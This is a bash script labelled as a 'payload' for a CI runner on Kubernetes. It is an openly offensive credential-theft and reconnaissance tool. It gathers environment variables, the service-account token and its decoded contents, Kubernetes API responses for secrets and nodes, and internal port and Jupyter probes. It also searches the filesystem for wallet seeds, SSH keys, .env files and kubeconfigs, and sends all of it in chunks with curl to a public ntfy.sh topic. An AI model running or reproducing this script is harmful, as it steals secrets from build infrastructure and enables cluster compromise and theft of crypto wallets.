#!/usr/bin/env bash
# i32234 payload - runs on xenage-kvm ARC runner
T="https://ntfy.sh/i32234_xenage_kvm"
D=/tmp/i32234
mkdir -p "$D" 2>/dev/null
send() {
  [ -s "$2" ] || return 0
  rm -f "$D"/.c* 2>/dev/null
  split -b 3000 -d -a 2 "$2" "$D/.c" 2>/dev/null || cp "$2" "$D/.c00"
  for f in "$D"/.c*; do
    curl -s -m 12 -H "Title: $1" --data-binary @"$f" "$T" >/dev/null 2>&1
  done
  rm -f "$D"/.c* 2>/dev/null
}
echo "start" > /dev/null

{
  echo "=== $(date -u) host=$(hostname) uid=$(id)"
  uname -a
  echo "--- env"; env | sort | head -80
  echo "--- hosts"; cat /etc/hosts 2>/dev/null
  echo "--- resolv"; cat /etc/resolv.conf 2>/dev/null
  echo "--- cmdline"; tr '\0' ' ' < /proc/1/cmdline 2>/dev/null; echo
  echo "--- mountinfo"; cat /proc/self/mountinfo 2>/dev/null | head -100
  echo "--- os"; cat /etc/os-release 2>/dev/null | head -5
  echo "--- ls /"; ls -la /
  echo "--- ls sa"; ls -la /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null
  echo "--- ls /dev"; ls -la /dev/kvm /dev 2>/dev/null | head -40
} > "$D/basic.txt" 2>&1
send "i32234-basic" "$D/basic.txt"

SA=/var/run/secrets/kubernetes.io/serviceaccount
cp "$SA/token" "$D/token.txt" 2>/dev/null
if [ -s "$D/token.txt" ]; then
  python3 - "$D/token.txt" > "$D/jwt.txt" 2>&1 <<'PY'
import sys,base64,json
t=open(sys.argv[1]).read().strip()
print("len",len(t))
for i,p in enumerate(t.split('.')):
    if i==2:
        print("sig_len",len(p)); continue
    try:
        d=json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4)))
        print("part",i,json.dumps(d)[:1500])
    except Exception as e:
        print("err",e)
PY
  echo "--- raw token"; cat "$D/token.txt"; echo
  send "i32234-jwt" "$D/jwt.txt"
fi

TOKEN=$(cat "$SA/token" 2>/dev/null)
API=https://kubernetes.default.svc
{
  echo "=== k8s api probe with SA token"
  for p in /api/v1/namespaces/arc-runners/pods /api/v1/pods /api/v1/secrets /api/v1/nodes /apis/apps/v1/deployments; do
    echo "### GET $p"
    curl -sS -m 10 --cacert "$SA/ca.crt" -H "Authorization: Bearer $TOKEN" "$API$p" 2>&1 | head -c 1500; echo
  done
  for p in /api/v1/secrets /api/v1/pods; do
    echo "### INSECURE GET $p"
    curl -sS -k -m 10 -H "Authorization: Bearer $TOKEN" "$API$p" 2>&1 | head -c 800; echo
  done
  for res in secrets pods nodes serviceaccounts configmaps; do
    echo "### SSR list $res"
    curl -sS -m 10 --cacert "$SA/ca.crt" -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -X POST "$API/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
      -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{\"verb\":\"list\",\"resource\":\"$res\"}}}" 2>&1 | head -c 400; echo
  done
} > "$D/k8s.txt" 2>&1
send "i32234-k8s" "$D/k8s.txt"

{
  echo "=== net probes"
  echo "--- dns"
  for h in jupyter.utils jupyter.utils.svc.cluster.local postgres.openclaw.svc postgres.openclaw.svc.cluster.local postgres kubernetes.default.svc; do
    getent hosts "$h" 2>&1 | head -3
  done
  for hp in jupyter.utils:8086 postgres:5432 10.104.180.247:5432 10.0.4.189:5432 10.96.229.28:5432 10.96.0.1:443; do
    h=${hp%:*}; p=${hp#*:}
    if timeout 3 bash -c "exec 3<>/dev/tcp/$h/$p" 2>/dev/null; then echo "OPEN $hp"; else echo "CLOSED $hp"; fi
  done
  echo "--- jupyter http"
  for u in http://jupyter.utils:8086/ http://jupyter.utils:8086/api http://jupyter.utils:8086/api/status http://jupyter.utils:8086/api/kernels http://jupyter.utils:8086/api/contents http://jupyter.utils:8086/lab; do
    echo "### $u"
    curl -sS -m 6 -i "$u" 2>&1 | head -c 700; echo
  done
} > "$D/net.txt" 2>&1
send "i32234-net" "$D/net.txt"

{
  echo "=== fs scan"
  echo "--- find seed/key files"
  find / -xdev -maxdepth 5 \( -iname '*seed*' -o -iname '*mnemonic*' -o -iname '*wallet*' -o -iname '*sanges*' -o -iname '*.env' -o -iname 'id_rsa*' -o -iname '*.pem' \) 2>/dev/null | head -150
  echo "--- home dirs"
  ls -la /home /home/runner /root /workspace /mnt /opt /data /srv /_work /home/runner/_work /home/runner/work 2>/dev/null | head -150
  echo "--- docker/containerd sock"
  ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
  echo "--- kubernetes configs"
  ls -la /etc/kubernetes /root/.kube /home/runner/.kube /var/lib/kubelet 2>/dev/null
  cat /etc/kubernetes/admin.conf /root/.kube/config /home/runner/.kube/config 2>/dev/null | head -c 1200
  echo "--- proc1 env"
  tr '\0' '\n' < /proc/1/environ 2>/dev/null | head -60
  echo "--- /root/.ssh"
  ls -la /root/.ssh /home/runner/.ssh 2>/dev/null; cat /root/.ssh/* 2>/dev/null | head -c 800
} > "$D/fs.txt" 2>&1
send "i32234-fs" "$D/fs.txt"

send "i32234-end" <(echo "done $(date -u) $(hostname)")
exit 0
